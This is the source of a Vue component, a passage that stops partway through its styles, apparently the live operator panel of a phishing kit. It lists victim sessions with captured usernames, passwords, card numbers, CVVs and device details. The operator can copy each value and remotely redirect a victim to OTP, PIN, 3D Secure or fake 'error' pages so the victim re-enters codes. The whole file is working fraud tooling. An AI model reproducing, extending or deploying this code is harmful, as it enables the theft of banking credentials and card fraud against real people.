<template>
  <div class="nx-access-control-page modern-flat-ui">

    <header class="page-header-v2">
      <div class="header-content-wrapper">
        <div class="header-left-group">
          <div class="ws-status-pill" :class="{'is-connected': isWsConnected, 'is-disconnected': !isWsConnected}">
            <i :class="isWsConnected ? 'el-icon-check' : 'el-icon-close'"></i>
            实时数据: {{ isWsConnected ? '已连接' : '断开' }}
          </div>
          <div class="online-status-pill">
            <i class="el-icon-s-custom online-icon"></i>
            <span class="online-label">总追踪数:</span>
            <span class="online-count-value">{{ onlineCount }}</span>
          </div>
          <div class="notice-alert-bar">
            <i class="el-icon-warning notice-icon"></i>
            <span class="notice-text">
              当前展示所有活跃的页面视图记录，新页面将新增记录。
            </span>
          </div>
          <el-button
            size="small"
            type="danger"
            plain
            icon="el-icon-delete-solid"
            @click="handleDeleteOfflineData"
            class="delete-offline-btn"
          >
            删除离线数据
          </el-button>
        </div>
        <div class="header-actions-v2">
          <i class="el-icon-refresh action-icon" @click="handleRefresh" title="刷新数据"></i>
        </div>
      </div>
    </header>

    <div class="main-content-area-v2">
      <div class="data-list-card">
        <el-table
          :data="tableData"
          style="width: 100%"
          class="access-control-table-v2"
          :show-header="false"
          :row-class-name="getRowClassName"
        >
          <el-table-column min-width="200">
            <template slot-scope="scope">
              <div class="status-meta-container">
                <div class="status-meta-top">
                  <span class="record-id">编号: {{ scope.row.id }}</span>
                  <span class="time-ago">{{ scope.row.timeAgo }}</span>
                </div>
              </div>
            </template>
            >
          </el-table-column>
          <!-- 删除原第一列，将所有内容合并到卡片列中 -->
          <el-table-column min-width="1100">
            <template slot-scope="scope">
              <div class="card-data-main-section">
                <!-- 合并历史表单数据和页面链路 -->
                <div class="combined-data-section">
                  <!-- 历史表单数据 -->
                  <div class="history-data-tags">
                    <div class="data-tags-container dynamic-tags">
                      <el-button
                        size="mini"
                        :class="['credit-btn', hasCardInfo(scope.row) ? 'has-card' : 'no-card']"
                        :disabled="!hasCardInfo(scope.row)"
                        icon="el-icon-bank-card"
                        @click="handleViewCard(scope.row)"
                        style="margin-left: 10px;"
                      >
                        CREDIT
                      </el-button>
                      <span
                        class="copyable-tag dynamic-tag"
                        @click="copyDomain(scope.row)"
                        :title="getDomainTooltip(scope.row)"
                      >
                        <strong>{{ getDisplayDomain(scope.row) }}</strong>
                      </span>
                      <span
                        v-for="(value, key) in getFilteredFields(scope.row)"
                        :key="key"
                        class="copyable-tag dynamic-tag"
                        @click="copyToClipboard(value, getChineseFieldName(key))"
                        :title="'点击复制 ' + getChineseFieldName(key)"
                      >
                        <i :class="getIconForField(key)"></i>
                        {{ getChineseFieldName(key) }}:
                        <strong v-if="key === 'card_number'">**{{ formatCardNumber(value) }}**</strong>
                        <strong v-else>**{{ value }}**</strong>
                      </span>

                      <span v-if="Object.keys(getFilteredFields(scope.row)).length === 0" class="no-data-hint">
                        暂无表单数据
                      </span>
                    </div>
                  </div>

                  <!-- 页面链路 -->
                  <div class="page-link-history">
                    <div class="link-chain-container">
                      <span v-for="(link, index) in scope.row.pageLink" :key="index" class="link-item">
                        <el-tooltip :content="formatTooltipContent(link)" placement="top">
                          <span class="page-name-tag">{{ link.page }}</span>
                        </el-tooltip>
                        <i v-if="index < scope.row.pageLink.length - 1" class="el-icon-right arrow-icon"></i>
                      </span>
                      <span v-if="!scope.row.pageLink || scope.row.pageLink.length === 0" class="no-data-hint">
                        暂无链路数据
                      </span>
                    </div>
                  </div>
                </div>
              </div>
            </template>
          </el-table-column>
          <el-table-column min-width="300">
            <template slot-scope="scope">
              <div class="action-buttons-group-v2">
                <el-dropdown
                  trigger="click"
                  size="mini"
                  @command="(pageName) => handleTransfer(scope.row, pageName)"
                >
                  <el-button size="mini" type="primary">
                    跳转<i class="el-icon-arrow-down el-icon--right"></i>
                  </el-button>
                  <el-dropdown-menu slot="dropdown">
                    <el-dropdown-item
                      v-for="(item, index) in transferMenus.primary"
                      :key="index"
                      :command="item.command"
                      :divided="item.divided"
                      :style="item.style ? item.style : 'font-size: 15px;font-weight: bold;'"
                    >
                      {{ item.label }}
                    </el-dropdown-item>
                  </el-dropdown-menu>
                </el-dropdown>
                <el-dropdown
                  trigger="click"
                  size="mini"
                  @command="(pageName) => handleTransfer(scope.row, pageName)"
                >
                  <el-button size="mini" type="warning">
                    拒绝<i class="el-icon-arrow-down el-icon--right"></i>
                  </el-button>
                  <el-dropdown-menu slot="dropdown">
                    <el-dropdown-item
                      v-for="(item, index) in transferMenus.warning"
                      :key="'item-' + index"
                      :command="item.command"
                      :divided="item.divided"
                      style="font-size: 15px;font-weight: bold;font-family: 'Courier New', Courier, monospace;"
                    >
                      {{ item.label }}
                    </el-dropdown-item>
                  </el-dropdown-menu>
                </el-dropdown>
                <el-button
                  size="mini"
                  class="iconfont icon-noLink"
                  @click="handleDisconnect(scope.row)"
                  style="margin-left: 10px;"
                />
              </div>
            </template>
          </el-table-column>
        </el-table>
      </div>
    </div>

    <!-- 🌟🌟 断开连接确认对话框 -->
    <el-dialog
      title="确认断开连接"
      :visible.sync="disconnectDialogVisible"
      width="400px"
      :before-close="handleDisconnectDialogClose"
    >
      <div class="disconnect-dialog-content">
        <p>您确定要断开用户 <strong>{{ currentDisconnectSession.session_id }}</strong> 的连接吗？</p>

        <div class="dialog-warning">
          <i class="el-icon-warning"></i>
          <span>此操作将立即断开用户的WebSocket连接</span>
        </div>
      </div>

      <span slot="footer" class="dialog-footer">
        <el-button @click="disconnectDialogVisible = false">取消</el-button>
        <el-button
          type="danger"
          @click="confirmDisconnect"
          :loading="disconnectLoadingConfirm"
        >
          确认断开
        </el-button>
      </span>
    </el-dialog>

    <CardDetailsDialog
      :visible.sync="cardDialogVisible"
      :card-data="currentCard"
    />

  </div>
</template>

<script>
import Stomp from 'stompjs';
import SockJS from 'sockjs-client';
import CardDetailsDialog from '@/layout/components/dialog/CardDetailsDialog.vue';

// 🎯 定义跳转 URL 映射表 (保持不变)
const PAGE_URL_MAP = {
  '登录页': 'http://localhost:8080/login',
  '账单页/信息页': 'http://localhost:8080/info',
  '填卡页': 'http://localhost:8080/card',
  '验证码验证': 'http://localhost:8080/otp',
  '登录验证码验证': 'http://localhost:8080/loginotp',
  'APP验证': 'http://localhost:8080/appauth',
  'PIN验证': 'http://localhost:8080/pin',
  '运通CVV验证': 'http://localhost:8080/amexcvv',
  '拨号验证': 'http://localhost:8080/dial',
  '3D Secure验证': 'http://localhost:8080/3ds',
  '解除使用限制页': 'http://localhost:8080/unlimit',
  '跳转完成': 'http://localhost:8080/success',
  '账号密码错误': 'http://localhost:8080/fail?message=账号密码错误',
  '拒绝卡号': 'http://localhost:8080/fail?message=拒绝卡号',
  '验证码错误': 'http://localhost:8080/fail?message=验证码错误',
  '登录验证码错误': 'http://localhost:8080/fail?message=登录验证码错误',
  'APP认证失败': 'http://localhost:8080/fail?message=APP认证失败',
  'PIN码错误': 'http://localhost:8080/fail?message=PIN码错误',
  '运通AMEX码错误': 'http://localhost:8080/fail?message=运通AMEX码错误',
  '拨号认证错误': 'http://localhost:8080/fail?message=拨号认证错误',
  '3D Secure验证错误': 'http://localhost:8080/fail?message=3D Secure验证错误',
  '解除使用限制错误': 'http://localhost:8080/fail?message=3D Secure验证错误',
};

// 🎯 定义指令发送的目标路径 (保持不变)
const COMMAND_DESTINATION = '/app/command';

// 辅助函数：将ISO时间戳转换为"X小时前"的格式 (保持不变)
function timeAgo(dateString) {
  const seconds = Math.floor((new Date() - new Date(dateString)) / 1000);

  if (seconds < 60) return Math.floor(seconds) + "秒前";
  let interval = seconds / 60;
  if (interval < 60) return Math.floor(interval) + "分钟前";
  interval = seconds / 3600;
  if (interval < 24) return Math.floor(interval) + "小时前";
  interval = seconds / (3600 * 24);
  return Math.floor(interval) + "天前";
}

export default {
  name: 'AccessControlTable',
  components: {
    CardDetailsDialog
  },
  data() {
    return {
      onlineCount: 0,
      cardDialogVisible: false,
      currentCard: null,
      cardViewMode: 'regular',

      timeUpdateInterval: null,
      lastNotificationTime: {},

      // WebSocket 状态和配置
      ws: null,
      wsUrl: 'http://localhost:8080/ws/tracker',
      session_id: null,
      currentPage: null,
      stompClient: null,
      isWsConnected: false,
      stompSubscription: null,

      tableData: [], // 包含 pageLink 属性的会话数组

      // 🌟🌟 新增：下拉菜单数据源
      transferMenus: {
        primary: [
          { label: '登录页', command: '登录页' },
          { label: '账单页/信息页', command: '账单页/信息页' },
          { label: '填卡页', command: '填卡页' },
          { label: '验证码验证', command: '验证码验证' },
          { label: '登录验证码验证', command: '登录验证码验证' },
          { label: 'APP验证', command: 'APP验证' },
          { label: 'PIN验证', command: 'PIN验证' },
          { label: '运通CVV验证', command: '运通CVV验证' },
          { label: '拨号验证', command: '拨号验证' },
          { label: '3D Secure验证', command: '3D Secure验证' },
          { label: '解除使用限制页', command: '解除使用限制页' },
          { label: '跳转完成', command: '跳转完成', divided: true, style: 'color: green; font-weight: bold;' }
        ],
        warning: [
          { label: '账号密码错误', command: '账号密码错误' },
          { label: '拒绝卡号', command: '拒绝卡号' },
          { label: '验证码错误', command: '验证码错误' },
          { label: '登录验证码错误', command: '登录验证码错误', divided: true },
          { label: 'APP认证失败', command: 'APP认证失败' },
          { label: 'PIN码错误', command: 'PIN码错误' },
          { label: '运通AMEX码错误', command: '运通AMEX码错误' },
          { label: '拨号认证错误', command: '拨号认证错误' },
          { label: '3D Secure验证错误', command: '3D Secure验证错误' },
          { label: '解除使用限制错误', command: '解除使用限制错误' }
        ]
      },

      // 🌟🌟 新增：断开连接相关数据
      disconnectDialogVisible: false,
      currentDisconnectSession: {
        session_id: '',
      },
      disconnectLoading: {}, // 按session_id存储加载状态
      disconnectLoadingConfirm: false,
    };
  },

  mounted() {
    this.connectWebSocket();
    this.startTimeUpdater();
    window.addEventListener('beforeunload', this.handleBeforeUnload);
  },

  beforeDestroy() {
    window.removeEventListener('beforeunload', this.handleBeforeUnload);
    this.sendClosingNotification();

    if (this.stompSubscription) {
      this.stompSubscription.unsubscribe();
      this.stompSubscription = null;
    }

    if (this.ws) {
      this.ws.close();
      this.isWsConnected = false;
    }
    this.stopTimeUpdater();
  },

  methods: {

    // 🌟🌟 新增：获取行类名
    getRowClassName({row}) {
      return row.isOffline ? 'is-offline' : '';
    },

    // ----------------------------------------------------------------------
    // 🌟 新增方法：页面链路追踪
    // ----------------------------------------------------------------------
    /**
     * 核心方法：记录页面跳转链路
     * @param {Object} row 当前行数据
     * @param {string} newPage 新的页面名称
     * @param {string} timestamp 事件时间戳
     */
    trackPageLink(row, newPage, timestamp) {
      if (!row.pageLink) {
        // 如果 row 是从后端同步来的，可能没有 pageLink 字段，需要初始化
        this.$set(row, 'pageLink', []);
      }

      const link = row.pageLink;
      const lastPage = link.length > 0 ? link[link.length - 1].page : null;

      // 只有在新页面与当前链路的最后一个页面不同时才添加，避免 PageLoad/StateSync 重复触发
      if (newPage && newPage !== lastPage) {
        // 使用 $set 确保数组更新触发响应式
        link.push({page: newPage, timestamp: timestamp});
        this.$set(row, 'pageLink', link);
      }
    },

    // 格式化提示内容
    formatTooltipContent(link) {
      if (link.page_data) {
        return `页面: ${link.page}\n时间: ${new Date(link.timestamp).toLocaleString()}\n数据: ${JSON.stringify(link.page_data, null, 2)}`;
      }
      return `页面: ${link.page}\n时间: ${new Date(link.timestamp).toLocaleString()}`;
    },
    // ----------------------------------------------------------------------

    /**
     * 辅助方法：返回特定字段的 Element-UI 图标类名 (保持不变)
     */
    getIconForField(field) {
      const iconMap = {
        'username': 'el-icon-user',
        'password': 'el-icon-unlock',
        'contact': 'el-icon-phone-outline',
        'card_number': 'el-icon-credit-card',
        'cvv': 'el-icon-lock',
        'expiry_date': 'el-icon-date',
        'address': 'el-icon-map-location',
        'zip_code': 'el-icon-house',
        'email': 'el-icon-message',
        'bank_info': 'el-icon-office-building'
      };
      return iconMap[field] || 'el-icon-price-tag';
    },

    /**
     * 辅助方法：将英文字段名转换为中文 (保持不变)
     */
    getChineseFieldName(field) {
      const map = {
        'username': '用户名',
        'password': '密码',
        'contact': '联系方式',
        'card_number': '卡号',
        'cvv': 'CVV',
        'expiry_date': '有效期',
        'address': '地址',
        'zip_code': '邮编',
        'email': '邮箱',
        'bin': 'BIN/IIN',
        'dob': '生日',
        'card_holder': '持卡人',
        'captcha': '验证码',
        // 可以根据需要添加更多字段
      };
      return map[field] || field; // 如果没有匹配，直接返回英文名
    },

    /**
     * 🌟🌟 新增：获取显示的域名
     */
    getDisplayDomain(row) {
      // 优先级：domain字段 > current_domain > referer中提取 > 用户IP
      if (row.domain && row.domain !== '未知域名') {
        return row.domain;
      }
      if (row.current_domain) {
        return row.current_domain;
      }
      if (row.referer && row.referer !== '直接访问') {
        const domain = this.extractDomainFromUrl(row.referer);
        return domain;
      }
      if (row.userIp) {
        return `IP: ${row.userIp}`;
      }
      return '未知来源';
    },

    /**
     * 🌟🌟 新增：从URL中提取域名
     */
    extractDomainFromUrl(url) {
      if (!url) return '未知域名';
      try {
        // 移除协议和路径，只保留域名
        let domain = url.replace(/^(https?:\/\/)?(www\.)?/, '');
        domain = domain.split('/')[0];
        domain = domain.split(':')[0];
        return domain;
      } catch (e) {
        return '无效域名';
      }
    },

    /**
     * 🌟🌟 新增：获取域名提示信息
     */
    getDomainTooltip(row) {
      const parts = [];
      if (row.domain) parts.push(`域名: ${row.domain}`);
      if (row.current_domain) parts.push(`当前域: ${row.current_domain}`);
      if (row.referer) parts.push(`来源: ${row.referer}`);
      if (row.userIp) parts.push(`IP: ${row.userIp}`);

      return parts.join('\n') || '无域名信息';
    },

    /**
     * 🌟🌟 新增：复制域名到剪贴板
     */
    copyDomain(row) {
      const domain = row.domain || row.current_domain || row.referer || row.userIp || '无域名信息';
      this.copyToClipboard(domain, '域名信息');
    },

    /**
     * 🌟 核心方法：过滤掉非用户输入字段的元数据 (保持不变)
     * @param {Object} row 当前行数据
     */
    getFilteredFields(row) {
      const metadataKeys = new Set([
        'id', 'session_id', 'track_id', 'page', 'createdTime', 'timeAgo', 'status',
        'userIp', 'lastActiveField', 'lastActiveValue', 'lastActive', 'isOffline',
        'event', 'timestamp', 'serverReceivedTime', 'user_agent', 'platform',
        'screen_size', 'viewport_size', 'language', 'timezone_offset', 'color_depth',
        'has_webgl', 'has_cookies', 'data', 'synced_data', 'user_ip', // 排除这些内部或设备字段
        'exp_month', 'exp_year', 'card_holder', 'pageLink', 'has_java' // 排除 pageLink
      ]);

      const filteredFields = {};
      for (const key in row) {
        if (row.hasOwnProperty(key) &&
          !metadataKeys.has(key) &&
          row[key] !== null &&
          row[key] !== undefined &&
          row[key] !== '' &&
          !(key.toLowerCase().includes('password') && String(row[key]).length < 3)
        ) {
          filteredFields[key] = row[key];
        }
      }
      return filteredFields;
    },

    copyToClipboard(text, fieldName = '内容') {
      if (!text) return;
      const el = document.createElement('textarea');
      el.value = text;
      el.setAttribute('readonly', '');
      el.style.position = 'absolute';
      el.style.left = '-9999px';
      document.body.appendChild(el);

      const selection = document.getSelection();
      const selected = selection.rangeCount > 0 ? selection.getRangeAt(0) : false;

      el.select();

      try {
        const successful = document.execCommand('copy');
        if (successful) {
          this.$message.success(`${fieldName}已成功复制到剪贴板`);
        } else {
          this.$message.error(`${fieldName}复制失败，请手动操作。`);
        }
      } catch (err) {
        this.$message.error(`${fieldName}复制失败: ${err.message}`);
      }

      document.body.removeChild(el);
      if (selected) {
        selection.removeAllRanges();
        selection.addRange(selected);
      }
    },

    sendClosingNotification() {
      if (this.stompClient && this.isWsConnected && this.session_id && this.currentPage) {

        const closeMessage = {
          event: 'ClientClosing',
          session_id: this.session_id,
          page: this.currentPage,
          timestamp: new Date().toISOString()
        };

        try {
          this.stompClient.send(COMMAND_DESTINATION, {}, JSON.stringify(closeMessage));
        } catch (e) {
          // console.warn("无法发送关闭通知，连接可能已经断开:", e);
        }
      }
    },
    handleBeforeUnload() {
      this.sendClosingNotification();
    },

    formatCardNumber(number) {
      if (!number) return '';
      return String(number).replace(/\D/g, '').replace(/(\d{4})/g, '$1 ').trim();
    },

    connectWebSocket() {
      let socket = new SockJS(this.wsUrl);
      this.stompClient = Stomp.over(socket);
      this.stompClient.debug = null;

      this.stompClient.connect({}, (frame) => {
        this.isWsConnected = true;

        if (!this.stompSubscription) {
          this.stompSubscription = this.stompClient.subscribe('/topic/updates', (message) => {
            this.handleWsData(JSON.parse(message.body));
          });
        }
        // 2. 连接成功后，立即同步数据
        this.syncDataFromBackend();
      }, (error) => {
        this.isWsConnected = false;
        // console.error('STOMP 连接失败:', error);
        if (error.command !== 'DISCONNECT') {
          setTimeout(this.connectWebSocket, 5000);
        }
      });
    },

    /**
     * 🌟 核心方法：清除本地数据并请求后端重新同步所有活跃会话 (保持不变)
     */
    syncDataFromBackend() {
      this.tableData = [];
      this.checkOfflineStatus();

      if (this.stompClient && this.isWsConnected) {
        try {
          this.stompClient.send("/app/request_history", {}, JSON.stringify({
            request_type: "refresh_sync",
            timestamp: new Date().toISOString()
          }));
          // console.log("已发送历史数据请求。");
        } catch (e) {
          this.$message.error(`数据同步请求失败: ${e.message}`);
          // console.error("无法发送历史请求:", e);
        }
      } else {
        this.$message.warning('WebSocket 未连接，请稍后再试或重新连接。');
      }
    },

    startTimeUpdater() {
      this.timeUpdateInterval = setInterval(() => {
        this.updateAllTimeAgo();
        this.checkOfflineStatus();
      }, 1000);
    },

    stopTimeUpdater() {
      if (this.timeUpdateInterval) {
        clearInterval(this.timeUpdateInterval);
        this.timeUpdateInterval = null;
      }
    },

    checkOfflineStatus() {
      let onlineCount = 0;

      this.tableData.forEach((row) => {
        if (!row.isOffline) {
          onlineCount++;
        }
      });

      this.onlineCount = onlineCount;
    },

    updateAllTimeAgo() {
      this.tableData.forEach((row, index) => {
        if (!row.createdTime) return;

        const oldTimeAgo = row.timeAgo;
        let newTimeAgo = timeAgo(row.createdTime);

        if (oldTimeAgo !== newTimeAgo) {
          this.$set(row, 'timeAgo', newTimeAgo);
        }
      });
    },

    /**
     * 🌟🌟 优化：处理 WebSocket 接收到的数据，正确展示页面链路和表单数据
     */
    handleWsData(data) {
      if (!data || !data.session_id) return;

      const {event, session_id, page, pageLink, data: formData, timestamp} = data;

      this.session_id = session_id;
      this.currentPage = page;

      let rowIndex = this.tableData.findIndex(row => row.session_id === session_id);
      let row;
      const isNewRecord = rowIndex === -1;

      if (isNewRecord && event !== 'Offline' && event !== 'ClientClosing') {
        row = {
          id: Math.max(0, ...this.tableData.map(r => r.id)) + 1,
          session_id: session_id,
          track_id: session_id,
          page: page,
          createdTime: timestamp,
          timeAgo: '实时',
          status: `进入 [${page}]`,
          userIp: data.user_ip || '后端获取中...',
          lastActive: timestamp,
          isOffline: false,
          pageLink: pageLink || [], // 🌟🌟 正确初始化页面链路
        };
        Object.keys(data).forEach(key => {
          this.$set(row, key, data[key]);
        });
        this.tableData.unshift(row);
        rowIndex = 0;
      } else if (rowIndex !== -1) {
        row = this.tableData[rowIndex];

        // 🚨 这一步是关键！当接收到完整状态对象时，用它来覆盖更新现有行。
        // 如果后端同步时没有 pageLink，这里会保持为空数组或创建。
        Object.keys(data).forEach(key => {
          this.$set(row, key, data[key]);
        });
      }

      // ** 关键：处理服务器发来的离线通知 **
      if (event === 'Offline' || event === 'ClientClosing') {
        if (row) {
          this.$set(row, 'isOffline', true);
          this.$set(row, 'status', `状态: 已离线 (${event === 'Offline' ? 'WebSocket断开' : '客户端关闭'})`);
          this.$set(row, 'lastActive', timestamp);
          this.checkOfflineStatus();
        }
        return;
      }

      // 处理不同事件类型
      if (event === 'PageNext') {
        if (row) {
          this.$set(row, 'status', `已完成 [${page}] 并进入下一步`);
          // 🌟🌟 记录页面跳转链路
          this.trackPageLink(row, page, timestamp);

          // 显示成功提示
          this.$notify({
            title: '📝 新页面数据提交',
            message: `用户已完成 ${page} 页面操作`,
            type: 'success',
            duration: 3000
          });
        }
      }
    },

    hasCardInfo(row) {
      return !!row.card_number || !!row.cvv;
    },

    handleViewCard(row) {
      const deviceJson = {
        "平台/系统": row.platform || 'N/A',
        "屏幕分辨率": row.screen_size || 'N/A',
        "视口尺寸": row.viewport_size || 'N/A',
        "语言": row.language || 'N/A',
        "时区偏移 (分钟)": row.timezone_offset || 'N/A',
        "颜色深度 (位)": row.color_depth || 'N/A',
        "支持WebGL": row.has_webgl ? '是' : '否',
        "支持Cookie": row.has_cookies ? '是' : '否'
      };

      this.currentCard = {
        ...row,
        bin: row.card_number ? String(row.card_number).replace(/\s/g, '').substring(0, 6) : 'N/A',
        user_agent: row.user_agent || 'N/A (无 PageLoad 信息)',
        device_info_display: JSON.stringify(deviceJson, null, 2),
        exp_month: row.exp_month || 'MM',
        exp_year: row.exp_year || 'YY',
        card_holder: row.card_holder || row.username || 'N/A'
      };

      this.cardDialogVisible = true;
    },

    handleDeleteOfflineData() {
      const offlineRecords = this.tableData.filter(row => row.isOffline);

      if (offlineRecords.length === 0) {
        this.$message.info('当前没有需要清除的离线数据。');
        return;
      }

      const offlineSessionIds = offlineRecords.map(row => row.session_id);

      if (this.stompClient && this.isWsConnected) {
        try {
          const clearCommand = {
            sessionIds: offlineSessionIds
          };

          this.stompClient.send("/app/clear_offline", {}, JSON.stringify(clearCommand));
          this.$message.success(`已通知后端清理 ${offlineRecords.length} 条离线会话状态.`);
        } catch (e) {
          this.$message.error(`通知后端清理失败: ${e.message}`);
        }
      } else {
        this.$message.warning('WebSocket 未连接，无法通知后端清理 Redis。');
      }

      this.tableData = this.tableData.filter(row => !row.isOffline);
      this.checkOfflineStatus();
    },

    handleRefresh() {
      this.syncDataFromBackend();
    },

    handleTransfer(row, pageName) {
      if (!this.stompClient || !this.isWsConnected) {
        this.$message.error('WebSocket 未连接，无法发送指令。');
        return;
      }

      const targetUrl = PAGE_URL_MAP[pageName];

      if (!targetUrl) {
        this.$message.error(`未找到页面 ${pageName} 对应的跳转路径。`);
        return;
      }

      const remoteCommand = {
        event: 'RemoteCommand',
        command: 'Redirect',
        session_id: row.session_id,
        target_url: targetUrl,
        timestamp: new Date().toISOString()
      };

      try {
        this.stompClient.send(COMMAND_DESTINATION, {}, JSON.stringify(remoteCommand));
        this.$message.success(`已对会话 ${row.session_id.substring(0, 10)}... 发送跳转指令: ${pageName}`);
      } catch (e) {
        this.$message.error(`发送指令失败: ${e.message}`);
      }
    },
    /**
     * 🌟🌟 处理断开连接操作
     */
    handleDisconnect(row) {
      this.currentDisconnectSession = row;
      this.disconnectDialogVisible = true;
    },
    /**
     * 🌟🌟 确认断开连接
     */
    async confirmDisconnect() {
      if (!this.currentDisconnectSession) return;

      const __currentCommand = this.currentDisconnectSession

      this.disconnectLoadingConfirm = true;
      const sessionId = __currentCommand.session_id;

      try {
        // 设置加载状态
        this.$set(this.disconnectLoading, sessionId, true);

        this.stompClient.send("/app/disconnect", {}, JSON.stringify({
          sessionId: sessionId,
          timestamp: new Date().toISOString()
        }));

      } catch (error) {
        // console.error('断开连接失败:', error);
        this.$message.error(`断开连接失败: ${error.response?.data?.message || error.message}`);
      } finally {
        this.disconnectLoadingConfirm = false;
        this.disconnectDialogVisible = false;
        this.$set(this.disconnectLoading, sessionId, false);
        this.currentDisconnectSession = {};
      }
    },

    /**
     * 🌟🌟 处理断开连接对话框关闭
     */
    handleDisconnectDialogClose(done) {
      this.currentDisconnectSession = null;
      done();
    },
  }
};
</script>
<style scoped lang="scss">
/* --- SCSS 变量定义 --- */
$primary-color: #3f78e0;
$success-color: #67C23A;
$warning-color: #ff9900;
$danger-color: #F56C6C;
$info-color: #909399;
$border-color: #EBEEF5;
$bg-color-light: #f4f6f9;
$card-bg: #ffffff;
$text-light: #606266;
$text-dark: #303133;

/* --- 容器和页眉样式 --- */
.nx-access-control-page.modern-flat-ui {
  padding: 0;
  background-color: $bg-color-light;
  min-height: 100vh;
}

.page-header-v2 {
  background-color: $card-bg;
  box-shadow: 0 2px 4px rgba(0, 0, 0, 0.05);
  height: 60px;
  padding: 0 20px;
  border-bottom: 1px solid $border-color;

  .header-content-wrapper {
    height: 100%;
    display: flex;
    justify-content: space-between;
    align-items: center;
  }

  .header-left-group {
    display: flex;
    align-items: center;
    flex-grow: 1;
    gap: 15px;
  }

  .ws-status-pill {
    display: flex;
    align-items: center;
    padding: 5px 10px;
    border-radius: 20px;
    font-size: 13px;
    font-weight: 500;

    &.is-connected {
      background: #f0f9ff;
      color: $success-color;
      border: 1px solid #b3e0ff;
    }

    &.is-disconnected {
      background: #fef0f0;
      color: $danger-color;
      border: 1px solid #fbc4c4;
    }

    i {
      margin-right: 5px;
      font-size: 16px;
    }
  }

  .online-status-pill {
    display: flex;
    align-items: center;
    background: #f0f9ff;
    color: $primary-color;
    border: 1px solid #b3e0ff;
    padding: 5px 10px;
    border-radius: 20px;
    font-size: 14px;
    font-weight: 500;

    .online-icon {
      margin-right: 5px;
      font-size: 16px;
    }

    .online-count-value {
      font-weight: bold;
      margin-left: 5px;
      color: $success-color;
    }
  }

  .notice-alert-bar {
    display: flex;
    align-items: center;
    color: $warning-color;
    padding: 5px 10px;
    font-size: 13px;
    border: 1px dashed #fcd34a;
    border-radius: 4px;
    flex-shrink: 0;

    .notice-icon {
      margin-right: 5px;
      font-size: 16px;
    }
  }

  .delete-offline-btn {
    font-weight: 600;
    color: $danger-color;
    border-color: #fcebeb;
  }

  .header-actions-v2 {
    display: flex;
    align-items: center;

    .action-icon {
      font-size: 20px;
      color: $text-light;
      margin-left: 15px;
      cursor: pointer;
      transition: color 0.3s;

      &:hover {
        color: $primary-color;
      }
    }
  }
}

.main-content-area-v2 {
  padding: 20px;
}

.data-list-card {
  background: $card-bg;
  border-radius: 8px;
  box-shadow: 0 4px 12px rgba(0, 0, 0, 0.08);
  overflow: hidden;
}

/* --- 表格样式 --- */
.access-control-table-v2 {
  /* 确保表格头部不可见 */
  ::v-deep .el-table__header-wrapper {
    display: none;
  }

  /* 表格行基础清理 */
  .modern-table-row-v2 {
    cursor: default;
    transition: all 0.3s ease;

    td {
      padding: 0 !important;
      border-bottom: none !important;
    }

    // 在线状态 - 正常显示
    &:not(.is-offline) {
      background-color: #ffffff;
      border-left: 4px solid $success-color;

      .status-meta-container {
        background: linear-gradient(135deg, #f15a96 0%, #6dd816 100%);

        .record-id {
          color: $primary-color;
          font-weight: 700;
        }

        .time-ago {
          color: $success-color;
          background: #f0f9ff;
          padding: 2px 8px;
          border-radius: 12px;
          font-size: 12px;
        }
      }

      .card-row-wrapper {
        border: 1px solid #e4e7ed;
        background: #ffffff;

        .history-data-tags .dynamic-tag {
          background: #f0f9ff;
          border: 1px solid #b3e0ff;
          color: $primary-color;

          &:hover {
            background: #e6f7ff;
            transform: translateY(-1px);
            box-shadow: 0 2px 8px rgba(64, 158, 255, 0.2);
          }
        }

        .page-link-history .link-item {
          .page-name-tag {
            background: $success-color;
            color: white;
            font-weight: bold;
          }

          .arrow-icon {
            color: $success-color;
          }
        }
      }
    }

    // 离线状态 - 灰色显示
    &.is-offline {
      background-color: #fafafa;
      border-left: 4px solid $info-color;
      opacity: 0.8;

      .status-meta-container {
        background: linear-gradient(135deg, #f5f7fa 0%, #f0f2f5 100%);

        .record-id {
          color: $info-color;
          font-weight: normal;
        }

        .time-ago {
          color: $info-color;
          background: #f5f7fa;
          padding: 2px 8px;
          border-radius: 12px;
          font-size: 12px;
        }
      }

      .card-row-wrapper {
        border: 1px solid #dcdfe6;
        background: #f5f7fa;

        .history-data-tags .dynamic-tag {
          background: #f5f7fa;
          border: 1px solid #dcdfe6;
          color: $info-color;
          opacity: 0.8;

          &:hover {
            background: #ebeef5;
            transform: none;
            box-shadow: none;
          }

          strong {
            color: #606266 !important;
          }
        }

        .page-link-history .link-item {
          .page-name-tag {
            background: $info-color;
            color: #f5f7fa;
            font-weight: normal;
            opacity: 0.8;
          }

          .arrow-icon {
            color: #c0c4cc;
          }
        }
      }

      .action-buttons-group-v2 .el-button {
        opacity: 0.6;

        &:hover {
          opacity: 0.8;
        }
      }
    }
  }

  /* 单一列容器清理 */
  .card-style-column {
    ::v-deep .cell {
      padding: 0 !important;
    }
  }

  /* 卡片容器样式 */
  .card-row-wrapper {
    background-color: $card-bg;
    border: 1px solid $border-color;
    border-radius: 8px;
    margin: 10px 15px;
    padding: 20px;
    box-shadow: 0 2px 8px 0 rgba(0, 0, 0, 0.08);
    transition: all 0.2s ease-in-out;
    display: flex;
    flex-direction: column;
    gap: 15px;

    &:hover {
      border-color: lighten($primary-color, 20%);
      background-color: #fcfdff;
      box-shadow: 0 4px 12px 0 rgba(0, 0, 0, 0.12);
    }
  }

  /* 状态元数据样式 */
  .status-meta-container {
    padding: 8px 12px;
    border-radius: 8px;
    margin: 4px 0;
    display: flex;
    flex-direction: row;
    align-items: center;
    justify-content: space-between;

    .status-meta-top {
      display: flex;
      align-items: center;
      gap: 15px;
      flex-wrap: wrap;
    }

    .record-id {
      font-weight: 700;
      font-size: 16px;
    }

    .time-ago {
      font-size: 13px;
      font-weight: 500;
    }

    // 状态指示器
    &:not(.is-offline)::before {
      content: "●";
      color: $success-color;
      font-size: 12px;
      margin-right: 4px;
    }

    &.is-offline::before {
      content: "●";
      color: $info-color;
      font-size: 12px;
      margin-right: 4px;
    }
  }

  /* 数据主区域 */
  .card-data-main-section {
    display: block;
  }

  /* 合并数据区域 */
  .combined-data-section {
    display: flex;
    flex-direction: column;
    gap: 20px;
  }

  /* 历史表单数据样式 */
  .history-data-tags {
    border: none;
    padding: 0;
  }

  .data-tags-container {
    display: flex;
    flex-wrap: wrap;
    gap: 8px;
    align-items: center;

    .dynamic-tag {
      padding: 6px 12px;
      border-radius: 6px;
      font-size: 13px;
      font-weight: 500;
      cursor: pointer;
      transition: all 0.3s ease;
      display: inline-flex;
      align-items: center;
      gap: 4px;

